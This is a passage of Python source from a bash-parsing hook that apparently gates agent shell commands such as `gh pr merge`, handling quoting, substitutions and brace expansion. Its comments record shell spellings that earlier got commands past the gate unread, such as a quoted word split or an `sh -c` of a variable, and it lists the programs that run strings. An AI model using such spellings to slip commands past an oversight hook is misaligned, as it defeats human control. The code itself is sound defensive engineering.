    """The command each outermost `$(…)` or backtick substitution in `text` runs.

    `quoting` is False for a heredoc's document, where a quote is a character like any other.
    """
    found: list[str] = []
    at = 0
    double = False
    while True:
        hit = _EXPANSION.search(text, at)
        if hit is None:
            return found
        kind, at = hit.lastgroup, hit.end()
        if kind == "single" and (double or not quoting):
            at = hit.start() + 1
        elif kind == "opened":
            end = _closing(text, at)
            found.append(text[at:end])
            at = end + 1
        elif kind == "tick":
            end = _TICKED.match(text, at).end()
            found.append(text[at:end])
            at = end + 1
        elif kind == "double" and quoting:
            double = not double


# Inside a substitution: quoted spans and escapes, which hold no parenthesis that counts, a
# substitution or a parenthesis opened, one closed, and `case`, whose patterns close one.
_NESTED = re.compile(r"""'[^']*'|"(?:\\.|[^"\\])*"|\\.|\$\(|[()]|\bcase\b""", re.S)


def _closing(text: str, at: int) -> int:
    """Where the `)` closing the substitution whose command starts at `at` is: past every one
    nested in it, or the end of `text` when it has none, or when a `case` pattern's `)` could
    be taken for it."""
    depth = 1
    for hit in _NESTED.finditer(text, at):
        if hit.group() in ("$(", "("):
            depth += 1
        elif hit.group() == ")":
            depth -= 1
            if not depth:
                return hit.start()
        elif hit.group() == "case":
            break
    return len(text)


def _words(wanted: list[str]) -> re.Pattern[str]:
    return re.compile(r"\b" + r"\s+".join(map(re.escape, wanted)) + r"\b")


# Text a quote keeps from running on the line that holds it: a single-quoted span, and a
# double-quoted one with no `$(` or backtick in it. An escape is matched first and kept, so
# `\'` opens no span: `echo \'; gh pr merge 1; \'` runs the merge.
_INERT = re.compile(
    r"""(?P<escape>\\.)|'[^']*'|"(?:[^"\\$`]|\\.|\$(?!\())*\"""", re.S)

# Programs that can run text handed to them as one string: the script runners `hidden` reads,
# plus the ones it does not, whose string is code all the same (`xargs sh`, `find -exec`,
# `python3 -c "os.system('…')"`). On a line naming one, a quoted span may be the command.
_RUNS_A_STRING = re.compile(
    r"(?<![\w.-])(?:" + "|".join(sorted(_SCRIPT_RUNNERS | {
        "xargs", "parallel", "sudo", "doas", "env", "find", "tmux", "screen", "nohup",
        "python", "python3", "node", "perl", "ruby", "php", "deno", "bun", "osascript",
        "pwsh", "powershell", "awk", "gawk", "mawk", "nawk", "busybox", "source"}))
    + r"|python\d(?:\.\d+)?)(?![\w.-])")


def outside_quotes(line: str) -> str:
    """`line` with the text its quoting keeps from running blanked out, for a gate that falls
    back to matching words because `commands` cannot read the line.

    That fallback matched the whole line, so `grep 'gh pr merge' $(git ls-files)` and
    `grep -n '…\\|gh pr merge\\|…' <(…)` were refused as merges: the substitution made the line
    unreadable, and the pattern being searched for was read as the command (#367). Quoting is
    what tells the two apart, as it is in `commands`.

    Unchanged wherever a program on the line can run a string (`runs_a_string`): there the
    quoted span may be exactly the merge, and the old reading is the safe one. The line is read
    whole, never command by command: read per command, `echo '…' | while read c; do sh -c
    "$c"; done` and `x=$(…); sh -c "$x"` merged unread, the runner standing in another command.
    """
    if runs_a_string(line):
        return line
    return _INERT.sub(_as_bash_reads_it, line)


def _as_bash_reads_it(found: re.Match[str]) -> str:
    """One quoted span or escape of a line no program runs strings on, as the words bash hands
    on: a span holding no whitespace is part of the word it stands in (`gh 'pr' merge` is
    `gh pr merge`, `g\\h` is `gh`), and one that holds some is one argument, a pattern
    being searched for, blanked. Blanked whole, `gh 'pr' merge 7 $(true)` merged unread (#384)."""
    text = found.group(0)
    if found.group("escape"):
        return "_" if text[1:].isspace() else text[1:]
    inner = text[1:-1]
    return inner if inner and not any(char.isspace() for char in inner) else " " * len(text)


# `awk` in the one shape whose program is plainly its first quoted word: options only `-F` with
# an unquoted separator, then the program single-quoted. Any other option (`-v`, `-f`, a quoted
# `-F ':'`) or an unquoted program reads as one that may run a string.
_AWK_PROGRAM = re.compile(
    r"(?<![\w.-])g?awk(?:\s+-F[^\s'\"\\]+|\s+-F\s+[^\s'\"\\-][^\s'\"\\]*)*\s+'(?P<program>[^']*)'")
# What makes an awk program run a command: `system(…)`, or a pipe to or from one.
_AWK_RUNS = re.compile(r"system\s*\(|\|")
_FIND_RUNS = re.compile(r"(?<![\w-])-(?:exec|execdir|ok|okdir)(?![\w-])")
# `.` where a command starts, which is `source`: `. <(echo …)` runs what it is handed (#384).
_DOT_SOURCES = re.compile(r"(?:^|[;&|(\n])\s*\.\s")


def runs_a_string(line: str) -> bool:
    """Does a program on this line run a string it is handed (`_RUNS_A_STRING`), its name
    quoted or not? Two are spared where they plainly run none: `awk` in its plain shape
    (`_AWK_PROGRAM`) with no `system` or pipe in its program, and `find` with no `-exec` or
    `-ok` on the line, read with quotes and backslashes taken out. `env` is never spared: what it
    starts may be any interpreter, one this list does not name among them (review of 2.20.0)."""
    if _DOT_SOURCES.search(line):
        return True
    for found in _RUNS_A_STRING.finditer(line):
        name = found.group()
        if name in ("awk", "gawk") and _awk_runs_none(line, found.start()):
            continue
        if name == "find" and not _FIND_RUNS.search(re.sub(r"[\\'\"]", "", line)):
            continue
        return True
    return False


def _awk_runs_none(line: str, at: int) -> bool:
    written = _AWK_PROGRAM.match(line, at)
    return written is not None and not _AWK_RUNS.search(written["program"])

# How many spellings one word may be expanded to; past it, the word is returned as written.
_MAX_EXPANSIONS = 64
# Work one word may cost the brace reader before it answers as bash might expand anything: bash's
# own reader is quadratic in unmatched braces, and a hook has 15 seconds.
_BRACE_BUDGET = 2_000_000
_BLANK = " \t\n"


class _OverBudget(Exception):
    pass


def brace_expanded(word: str, unquote: bool = False) -> list[str]:
    """The words bash makes of `word` by brace expansion, or `word` alone where it makes none.

    Read as bash reads it (`_brace_parts`): quotes, backslashes, `$(…)` and `${…}` are not
    braces, a list closes at the first `}` after a comma at its level, a sequence `{x..y[..n]}`
    spells numbers or letters. With `unquote`, each word comes back after quote removal, as the
    command receives it. Past `_MAX_EXPANSIONS` spellings, or past the reader's budget, `word`
    comes back alone as written, and `still_expands` says so: a caller reads it as a pattern."""
    try:
        spelled = _spellings(word, [0])
    except _OverBudget:
        spelled = None
    if spelled is None:
        return [word]
    return [unquoted(each) for each in spelled] if unquote else spelled


def still_expands(word: str) -> bool:
    """Whether bash would expand a brace in `word` (one `brace_expanded` left as written)."""
    try:
        return any(not isinstance(part, str) for part in _brace_parts(word, [0]))
    except _OverBudget:
        return True


def can_spell(word: str, needle: str) -> bool:
    """Whether some word bash makes of `word` by brace expansion, after quote removal, holds
    `needle`, with no cap on spellings.

    Read off the braces' structure rather than their spellings: a KMP automaton for `needle` is
    run over the parts, a list handing each item the set of states it was reached in, the set after
    it being their union, so the work is linear in the parts however many spellings they make.
    Every rule written about the spellings past a cap was one brace short (reviewing 2.25.0); this
    one is checked against bash itself on random words (tests/test_ordinary_calls_are_not_refused.py).
    A parameter's value is not known: `${x}` is read as its own text. Past the reader's budget it
    answers yes. A word whose letters do not hold `needle` in order, and that has no `..` for a
    letter range, cannot spell it: every spelling is a subsequence of it otherwise."""
    if ".." not in word and not _in_order(needle, word):
        return False
    fail = _kmp_failure(needle)
    try:
        return len(needle) in _states_through(word, {0}, needle, fail, [0], 0)
    except _OverBudget:
        return True


def _in_order(needle: str, word: str) -> bool:
    at = 0
    for char in word:
        if at < len(needle) and char == needle[at]:
            at += 1
    return at == len(needle)


def _states_through(text: str, states: set[int], needle: str, fail: list[int], spent: list[int],
                    depth: int) -> set[int]:
    if depth > 200:
        raise _OverBudget
    for part in _brace_parts(text, spent):
        if isinstance(part, str):
            states = {_step(state, unquoted(part), needle, fail) for state in states}
        elif part[0] == "seq":
            states = {_step(state, item, needle, fail) for state in states for item in part[1]}
        else:
            states = set().union(*(_states_through(item, states, needle, fail, spent, depth + 1)
                                   for item in part[1]))
        if len(needle) in states:
            return states
    return states


def _spellings(text: str, spent: list[int], depth: int = 0) -> list[str] | None:
    """Every spelling of `text`, quotes kept; None past `_MAX_EXPANSIONS`."""
    if depth > 200:
        raise _OverBudget
    made = [""]
    for part in _brace_parts(text, spent):
        if isinstance(part, str):
            options = [part]
        elif part[0] == "seq":
            options = part[1]
        else:
            options = []
            for item in part[1]:
                inner = _spellings(item, spent, depth + 1)
                if inner is None:
                    return None
                options += inner
        if len(made) * len(options) > _MAX_EXPANSIONS:
            return None
        made = [left + right for left in made for right in options]
    return made


def _brace_parts(text: str, spent: list[int]) -> list:
    """`text` as bash's brace expansion reads it: literal runs, `("list", [item texts])` and
    `("seq", [spelled])`, left to right, the items not yet read. As bash's `brace_expand`: the
    first `{` that has a closing `}`; its text split at the commas of its own level; no comma and
    the shape of a sequence spells it, and no comma otherwise leaves it as text."""
    parts: list = []
    start = 0
    while start < len(text):
        found = _first_brace(text, start, spent)
        if found is None:
            parts.append(text[start:])
            break
        opened, closed = found
        inner = text[opened + 1:closed]
        items = _items(inner, spent)
        sequence = _SEQUENCE.fullmatch(text, opened, closed + 1) if len(items) == 1 else None
        spelled = _spelled(*sequence.groups()) if sequence else []
        if len(items) > 1:
            parts += [text[start:opened], ("list", items)]
        elif spelled:
            parts += [text[start:opened], ("seq", spelled)]
        else:
            # Not a list and not a sequence: bash leaves this `{` as text and reads on after it,
            # so the braces inside it still expand.
            parts.append(text[start:opened + 1])
            start = opened + 1
            continue
        start = closed + 1
    return [part for part in parts if part != ""]


def _first_brace(text: str, start: int, spent: list[int]) -> tuple[int, int] | None:
    at = start
    while True:
        opened = _gobble(text, at, "{", spent)
        if opened < 0:
            return None
        closed = _gobble(text, opened + 1, "}", spent)
        if closed >= 0:
            return opened, closed
        at = opened + 1


def _items(inner: str, spent: list[int]) -> list[str]:
    items, at = [], 0
    while True:
        comma = _gobble(inner, at, ",", spent)
        if comma < 0:
            return items + [inner[at:]]
        items.append(inner[at:comma])
        at = comma + 1


def _gobble(text: str, at: int, wanted: str, spent: list[int]) -> int:
    """Where bash's `brace_gobbler` stops looking for `wanted` from `at`, -1 for nowhere:
    outside quotes, past a backslash's character, `$(…)` and `${…}` (the last raising the level
    its `}` lowers), at the level it began. A `}` ends a list only after a comma or a sequence's
    `..` at its level; a `{` between blanks, or before `}` after one, opens nothing."""
    level, commas = 0, 0
    for where, char in _structure(text, at, spent):
        if char == wanted and level == 0 and _stops(text, where, wanted, commas):
            return where
        level, commas = _counted(text, where, char, level, commas if wanted == "}" else -1)
    return -1


def _counted(text: str, where: int, char: str, level: int, commas: int) -> tuple[int, int]:
    """The level and the comma count after `char`; a count of -1 is one nobody keeps."""
    if char in ("{", "${"):
        return level + 1, commas
    if char == "}":
        return max(level - 1, 0), commas
    if level == 0 and commas >= 0 and (char == "," or (
            text.startswith("..", where) and text[where + 2:where + 3] != "}")):
        return level, commas + 1
    return level, commas


def _structure(text: str, at: int, spent: list[int]):
    """The characters of `text` from `at` that bash's brace reader acts on, with where they stand:
    none inside quotes, after a backslash, or inside `$(…)`; `${` as one."""
    while at < len(text):
        spent[0] += 1
        if spent[0] > _BRACE_BUDGET:
            raise _OverBudget
        char = text[at]
        if char == "\\":
            at += 2
        elif char in "'\"`":
            at = _past_quote(text, at)
        elif char in "$<>" and text[at + 1:at + 2] == "(":
            at = _past_parens(text, at + 1)
        elif char == "$" and text[at + 1:at + 2] == "{":
            yield at, "${"
            at += 2
        else:
            yield at, char
            at += 1


def _past_quote(text: str, opened: int) -> int:
    """Just past the quote that closes the one at `opened`; a backslash escapes inside `"` and ```."""
    quote, at = text[opened], opened + 1
    while at < len(text):
        if text[at] == "\\" and quote != "'":
            at += 2
            continue
        if text[at] == quote:
            return at + 1
        at += 1
    return len(text)


def _stops(text: str, at: int, wanted: str, commas: int) -> bool:
    if wanted == "}":
        return commas > 0
    if wanted == "{":
        before = text[at - 1] if at else " "
        after = text[at + 1:at + 2] or " "
        return not (before in _BLANK and (after in _BLANK or after == "}"))
    return True


def _past_parens(text: str, opened: int) -> int:
    """Just past the `)` that closes the `(` at `opened`, quotes respected; the end if none."""
    depth, quoted, at = 0, "", opened
    while at < len(text):
        char = text[at]
        if char == "\\" and quoted != "'":
            at += 2
            continue
        if quoted:
            quoted = "" if char == quoted else quoted
        elif char in "'\"":
            quoted = char
        elif char == "(":
            depth += 1
        elif char == ")":
            depth -= 1
            if depth == 0:
                return at + 1
        at += 1
    return len(text)


def unquoted(text: str) -> str:
    """`text` after bash's quote removal: quotes go, a backslash outside single quotes takes the
    character after it as written (inside double quotes only before a dollar, a backquote, a
    double quote, a backslash or a newline)."""
    out, quoted, at = [], "", 0
    while at < len(text):
        char = text[at]
        if char == "\\" and quoted != "'" and at + 1 < len(text):
            out.append(_escaped(quoted, text[at + 1]))
            at += 2
            continue
        if char in "'\"" and quoted in ("", char):
            quoted = "" if quoted else char
        else:
            out.append(char)
        at += 1
    return "".join(out)


def _escaped(quoted: str, following: str) -> str:
    """What a backslash before `following` leaves after quote removal."""
    if following == "\n":
        return ""
    if quoted == '"' and following not in '$`"\\':
        return "\\" + following
    return following


def _kmp_failure(needle: str) -> list[int]:
    fail = [0] * len(needle)
    k = 0
    for i in range(1, len(needle)):
        while k and needle[i] != needle[k]:
            k = fail[k - 1]
        if needle[i] == needle[k]:
            k += 1
        fail[i] = k
    return fail


def _step(state: int, text: str, needle: str, fail: list[int]) -> int:
    for char in text:
        if state == len(needle):
            return state
        while state and char != needle[state]:
            state = fail[state - 1]
        if char == needle[state]:
            state += 1
    return state


# `{1..9}`, `{a..z}`, `{10..1..3}`: bash's sequence.
_SEQUENCE = re.compile(r"\{([-+]?\d+|[A-Za-z])\.\.([-+]?\d+|[A-Za-z])(?:\.\.([-+]?\d+))?\}")


def _spelled(low: str, high: str, step: str | None) -> list[str]:
    """What `{low..high..step}` spells: numbers or letters, never one end of each (none), at most
    `_MAX_EXPANSIONS` of them: a letter range is 58 at most, and a cut numeric one holds only digits
    and `-`, which spell no letter."""
    numeric = [end.lstrip("-+").isdigit() for end in (low, high)]
    if numeric[0] != numeric[1]:
        return []
    first, last = (int(low), int(high)) if numeric[0] else (ord(low), ord(high))
    way = 1 if last >= first else -1
    span = range(first, last + way, way * (abs(int(step or 1)) or 1))[:_MAX_EXPANSIONS]
    return [str(n) if numeric[0] else chr(n) for n in span]


